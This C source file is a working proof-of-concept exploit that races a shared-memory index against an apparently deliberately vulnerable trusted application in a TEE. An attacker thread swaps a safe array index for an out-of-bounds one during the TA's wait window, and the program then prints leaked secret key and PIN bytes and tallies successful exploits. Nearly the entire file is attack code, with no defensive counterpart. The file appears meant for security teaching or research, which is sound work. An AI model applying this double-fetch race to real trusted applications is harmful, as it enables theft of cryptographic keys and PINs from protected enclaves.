//Index array flag vulnerability
#include <stdio.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <stdlib.h>
#include <tee_client_api.h>
#include <attack_ta.h>
#include "index_race_attack.h"

#define SAFE_INDEX 5 // original safe size
#define ARRAY_SIZE 10 

uint32_t min = 10;
uint32_t max = 20;
uint32_t randomNumberInRange = 0;

typedef struct {
	uint32_t *index_ptr;
	volatile int running;
} race_context_t;

// Thread that modifies shared memory during the race window
void *index_race_thread(void *arg)
{
	race_context_t *ctx = (race_context_t *)arg;

	while (ctx->running) {
        //ensure that first configuration is set
		while (ctx->running && *ctx->index_ptr != SAFE_INDEX) {
			usleep(10);  // wait 10us
		}

		if (!ctx->running) break;

		// Give TA time to read the initial index value
		usleep(500);  // Wait 500μs before attacking

		// NAttack during the TEE_Wait() window in the TA
		if (ctx->running && *ctx->index_ptr == SAFE_INDEX) {
            //TTACK_SIZE = random() % 100; //random index to try to read
            randomNumberInRange = (rand() % (max - min + 1)) + min; 
			*ctx->index_ptr = randomNumberInRange;  //This will correspond to the attack
			usleep(1000);  // Keep it at randomNumberInRange for 1ms to ensure it is used
		}
	}

	return NULL;
}

void print_memory_access(uint32_t index, uint32_t value, 
  uint32_t is_secret)
  {
      if (index < 10) {
          printf("   [PUBLIC] array[%u] = %u\n", index, value);
      } 
      else if (index >= 10 && index < 14) {
          printf("   [SECRET KEY LEAKED] byte %u of secret_key = 0x%02x\n",
                 index - 10, value);
      } 
      else if (index >= 14 && index < 18) {
          printf("   [SECRET PIN LEAKED] secret_pin[%u] = %u\n",
                 index - 14, value);
      } 
      else {
          printf("   [OUT OF BOUNDS] index %u = 0x%02x\n", index, value);
      }
  }

void run_race_condition_index_attack(TEEC_Context *ctx, TEEC_Session *sess){
    
    TEEC_Result res;
    TEEC_Operation op;//package sent to the TA
    TEEC_SharedMemory shm_index;
    
    printf("\n=================================\n\n");
    printf("\nThis demonstrates a shared memopry race condition vulnerability\n");
	printf("the index that access to the array is modified\n\n");

    pthread_t attacker_thread;
    race_context_t race_ctx;

    // Allocate shared memory for size parameter
	shm_index.size = sizeof(uint32_t);//size of index
	shm_index.flags = TEEC_MEM_INPUT | TEEC_MEM_OUTPUT; //Both directions
	shm_index.buffer = NULL;

	res = TEEC_AllocateSharedMemory(ctx, &shm_index);
	if (res != TEEC_SUCCESS) {
		printf("Failed to allocate shared memory for size: 0x%x\n", res);
		return;
	}

    // Set initial safe size
	*(uint32_t *)shm_index.buffer = SAFE_INDEX;
	race_ctx.index_ptr = (uint32_t *)shm_index.buffer;
	race_ctx.running = 1;

	// Start the attacker thread
	pthread_create(&attacker_thread, NULL, index_race_thread, &race_ctx);
    printf("Expected behavior: TA should only access array indices 0-9 (array size)\n");
    printf("Initial index: %d (safe)\n", SAFE_INDEX);
    printf("Attack: Racing to change index to 10-100(out-of-bounds)\n\n");


    // Invoke the vulnerable command multiple times
	int successful_exploits = 0;
	for (int i = 0; i < 10; i++) {
		// Reset to safe size before each attempt
		*race_ctx.index_ptr = SAFE_INDEX;

		// Invoke immediately to let TA read initial value
		// The race thread will change it during TEE_Wait()

		// Prepare operation
		memset(&op, 0, sizeof(op));//Clear any leftover data from previous use
		op.paramTypes = TEEC_PARAM_TYPES(
            TEEC_MEMREF_WHOLE, // params[0] = index (shared memory)
            TEEC_VALUE_OUTPUT, // params[1] = array value (simple value)
            TEEC_VALUE_OUTPUT,   // params[2] = leaked secret indicator
            TEEC_NONE  // params[3] = unused

		);

		// Set parameters using the shared memory
		op.params[0].memref.parent = &shm_index; // Which shared memory to use
		op.params[0].memref.offset = 0; // Start position in that memory
		op.params[0].memref.size = shm_index.size; // How many bytes to use

		// Invoke, the race thread will try to change size
		res = TEEC_InvokeCommand(sess, TA_ATTACK_CMD_VULNERABLE_INDEX,
			&op, NULL);

        if (res == TEEC_SUCCESS) {
            uint32_t final_index = *(uint32_t *)shm_index.buffer;
            uint32_t array_value = op.params[1].value.a;
            uint32_t leaked_secret = op.params[2].value.a;

            printf("Attempt %d: Index: %2u, Value: 0x%02x\n",
                    i + 1, final_index, array_value);

            // Visual breakdown of what was accessed
            print_memory_access(final_index, array_value, leaked_secret);

            // Only count actual secret leaks as successful exploits
            if (leaked_secret) {
                successful_exploits++;
            }
        }
        else {
			printf("Attempt %d: FAILED with error 0x%x\n", i+1, res);
		}
	}

	// Stop the attacker thread
	race_ctx.running = 0;
	pthread_join(attacker_thread, NULL);

	printf("\n=== Attack Results ===\n");
	printf("Total attempts: 10\n");
	printf("Successful exploits: %d\n", successful_exploits);
	printf("Success rate: %d%%\n", successful_exploits * 10);

	if (successful_exploits > 0) {
		printf("\nVulnerability confirmed: The TA access to Out-of-band values,\n");
	} else {
		printf("\nNo exploits succeeded.\n");
	}

	// Cleanup
	TEEC_ReleaseSharedMemory(&shm_index);

	printf("\nAttack complete\n");
}